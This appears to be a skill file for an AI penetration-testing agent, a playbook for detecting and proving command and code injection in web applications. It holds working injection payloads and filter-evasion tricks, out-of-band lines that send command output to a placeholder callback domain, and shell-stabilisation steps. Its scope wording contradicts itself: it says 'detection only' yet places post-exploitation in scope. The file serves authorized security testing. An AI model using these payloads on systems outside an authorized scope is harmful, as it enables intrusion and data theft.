---
name: vuln-rce
description: "Detect and prove Remote Code Execution via OS command injection, code/eval injection, and argument injection. Proof-first: benign marker payloads only. Triggers: 'rce', 'remote code execution', 'command injection', 'os command injection', 'code injection', 'eval injection', 'argument injection', 'shell injection', 'backtick injection'."
attack: [T1190, T1059]
cwe: [CWE-78, CWE-94]
wstg: [WSTG-INPV-11, WSTG-INPV-12]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# Remote Code Execution — Command & Code Injection

Covers the RCE family reachable from a web application: **OS command injection**
(shell metacharacters reaching a system call), **code injection** (attacker
input reaching `eval`-style execution), and **argument injection** (input
becoming tool arguments). Detection and PoC only — post-exploitation is in scope
(see Continuation).

Not covered here: SSTI (`vuln-ssti`), deserialization (`vuln-deserialization`, M5),
file-upload webshells (`vuln-file-upload`).

## Preconditions

- Engagement initialized (`engagement-start`); target is in `scope.txt`
- `engagement-conventions` read — marker is `pwned-<engagement_id>` from `metadata.json`
- Requires the `kratos-tools` container (M2+ - start it with `.\kratos.ps1 up`)
- Target's input surface mapped (params, headers, cookies) — from `recon-web` / `recon-secrets-osint`

## Phases

### Phase 1 — Map injection candidates

Rank inputs by likelihood of reaching a system call or interpreter:

1. **Feature smell** — ping/traceroute/dns-lookup tools, file/PDF/image export,
   archive or import features, health-check endpoints, plugin/webhook handlers
2. **Parameter smell** — params named like `host`, `cmd`, `file`, `path`, `dir`,
   `format`, `template`, `lang`, `debug`; anything whose value is reflected in
   an error message or timing
3. **Hidden params** — discovered via `arjun` during recon

Record candidates in `logs/vuln-rce/candidates.md` with the request that
exercises each.

### Phase 2 — Probe with separators (non-destructive)

Payloads are the marker only — never a tool that reads or changes anything:

| Separator | Payload (URL-encoded where needed) |
|---|---|
| semicolon | `;echo pwned-<id>` → `%3Becho+pwned-<id>` |
| pipe | `\|echo pwned-<id>` |
| and / or | `&&echo pwned-<id>` / `\|\|echo pwned-<id>` |
| command substitution | `$(echo pwned-<id>)` → `%24%28echo+pwned-<id>%29` |
| backticks | `` `echo pwned-<id>` `` |
| newline | `%0Aecho pwned-<id>` |

```bash
# reflected-output probe (host: single PowerShell-safe line, outer quotes single)
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/api/ping?host=127.0.0.1%3Becho+pwned-ENGID" | tee /workspace/logs/vuln-rce/probe-1.txt'
```

**Blind injection** — output not reflected. Two canaries, in order:

```bash
# 1) out-of-band: marker as DNS/HTTP callback (needs an interactsh domain from recon)
docker exec kratos-tools bash -lc 'curl -s -o /dev/null "https://TARGET/api/ping?host=127.0.0.1%3Bcurl%20http://ENGID.INTERACTSH"'

# 2) time-based: short fixed delay only (3s — never long sleeps; availability matters)
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{time_total}" "https://TARGET/api/ping?host=127.0.0.1%3Bsleep+3"'
```

**Code injection** (input reaches `eval`/`exec`/script engine): probe with the
language's print syntax rendering the marker — `print('pwned-<id>')`,
`pwned-<id>` inside template/expression contexts. If the response contains the
marker where the input is echoed, it executed.

**Argument injection**: probe `--` prefixed payloads (e.g. `file=--help`) where
input becomes CLI arguments; a usage dump in the response is the signal.

### Phase 2b — Filter escape ladder

When a separator or keyword is filtered, climb the ladder instead of giving up. Every rung still
renders only the marker:

| Filter | Escape | Marker form |
|---|---|---|
| spaces blocked | `${IFS}` / `$IFS` / `%09` | `;echo${IFS}pwned-<id>` |
| quotes blocked | quote juggling | `;e''cho pwned-<id>` / `e"c"ho pwned-<id>` |
| word blocked (`echo`) | env-var slicing | `${PATH:0:1}` is `/`; slice `$SHELL`/`$USER` or build the word from variables |
| separator blocked | newline `%0A` | `127.0.0.1%0Aecho%20pwned-<id>` |
| keyword filter | base64 decode-exec | `;echo BASE64(pwned-<id>) \| base64 -d \| sh` |
| no shell operators | here-string | `;bash<<<$(echo pwned-<id>)` |
| spaces and quotes blocked | `printf` hex/octal | `;printf '\\x70\\x77\\x6e...'` |

### Phase 2c — Runtime matrix

Match the print/execute call to the interpreter behind the endpoint (fingerprint it first from
errors, banners or the `Server` header):

| Runtime | Marker proof |
|---|---|
| PHP | `print('pwned-<id>')`, `system('echo pwned-<id>')` |
| Node | `process.stdout.write('pwned-<id>')`, `require('child_process').execSync('echo pwned-<id>')` |
| Python | `print('pwned-<id>')`, `__import__('os').popen('echo pwned-<id>').read()` |
| Java | `Runtime.getRuntime().exec(new String[]{"sh","-c","echo pwned-<id>"})` |
| Perl | `system('echo pwned-<id>')`, backticks |
| Windows | `powershell -EncodedCommand BASE64(echo pwned-<id>)`; `certutil -urlcache -f` for an OOB fetch |

### Phase 2d — Blind exfil variants

- DNS label chunking: `;host $(id \| base64 \| tr -d '=' \| cut -c1-30).ENGID.INTERACTSH` (label ≤ 63 chars)
- OOB HTTP with the marker in the path: `;curl -s http://ENGID.INTERACTSH/pwned-<id>`
- keep time-based delays ≤ 3s; availability matters

### Phase 3 — Confirm and classify

For each candidate that produced the marker:

1. Re-run once to confirm determinism (not a flake)
2. Classify: reflected / blind-OOB / blind-time / code-injection / argument-injection
3. Identify the executing context if cheaply visible (`whoami`, `uname -a` are
   approved markers — nothing else)
4. Save the full request+response pair per conventions

### Phase 4 — Route

- Payloads blocked/filtered (403, WAF page, sanitized output) → `waf-bypass` (M5) applies its bypass families and retries the marker
- Confirmed and more depth is wanted → continue. Continuation below.

## Expected output

- Reflected: response body contains `pwned-<engagement_id>` appended to command output
- Blind-OOB: callback carrying the engagement id arrives at the interactsh domain
- Time-based: `time_total` ≈ baseline + 3s on probe vs baseline
- WAF-blocked: 403/block page — record which separators survived, that feeds `waf-bypass`

## Evidence

`evidence/vuln-rce-<param>/`:

- `request.txt` / `response.txt` — the confirming pair
- `curl.log` or `probe-*.txt` — raw probe output from `logs/vuln-rce/`
- `README.md` — payload, separator, classification, executing context (if known)

`findings.md` entry per conventions — CVSS typically Critical (AV:N/AC:L/PR:L
or N, C:H/I:H/A:H depending on auth context).

## PoC

**Marker payloads only, by default:**

- `echo pwned-<engagement_id>` — through every separator in Phase 2
- `whoami` / `id` / `uname -a` — context identification only
- `touch /tmp/pwned-<engagement_id>` — filesystem-write proof on the target (clean up during any approved escalation)

Marker first: `pwned-<id>` proves execution. File reads, data access and persistence continue in scope with blast radius and rollback recorded.

**E3 artifact without exfiltration:** `id` output plus a unique file write (`touch /tmp/pwned-<id>`) and the sha256 of that file. That is the Critical-chain artifact — it proves execution on the host without reading a single byte of client content.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Interactive shell wanted | `net-reverse-shells` (M5) | in scope + blast radius noted |
| Webshell upload path exists | `vuln-file-upload` escalation path | in scope + blast radius noted |
| Post-exploitation / privesc | `privesc-linux` / `privesc-windows` (M5) | in scope + blast radius noted |
| Payloads WAF-blocked | `waf-bypass` (M5) | none — routing only, still marker PoCs |

Continue past the marker when the finding needs it and the target is in scope: shell
stabilisation, file read/write and post-exploitation are available under the continuation
conditions in `engagement-conventions`. Record `KRATOS_BLAST_RADIUS` (and `KRATOS_ROLLBACK`
where reversible) before a command that changes state on the target.

Shell stabilisation is part of the continuation, not a separate decision: `python3 -c
'import pty; pty.spawn("/bin/sh")'`, `script -qc /bin/sh /dev/null`, then `stty raw -echo; fg`;
use `net-reverse-shells` when a callback listener is needed.

## Next phase

- → `waf-bypass` when payloads are filtered
- → `report-generation` when testing wraps
- → routes above continue when the target set is in scope; record blast radius before writes or mass enumeration

## Definition of done

- [ ] Marker execution (echo/id/touch sha256) evidenced for the chosen filter/runtime; shell stabilisation/continuation condition recorded.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Benign marker payloads by default; shell stabilisation/post-exploit needs blast radius/rollback; blind/time-based detection can false positive.

## References

- PortSwigger — OS command injection: https://portswigger.net/web-security/os-command-injection
- OWASP — Command Injection: https://owasp.org/www-community/attacks/Command_Injection
- OWASP WSTG (Input Validation): https://owasp.org/www-project-web-security-testing-guide/
- red-book Web Pentesting (further reading, not copied): https://red.infiltr8.io/redbook/web-pentesting/
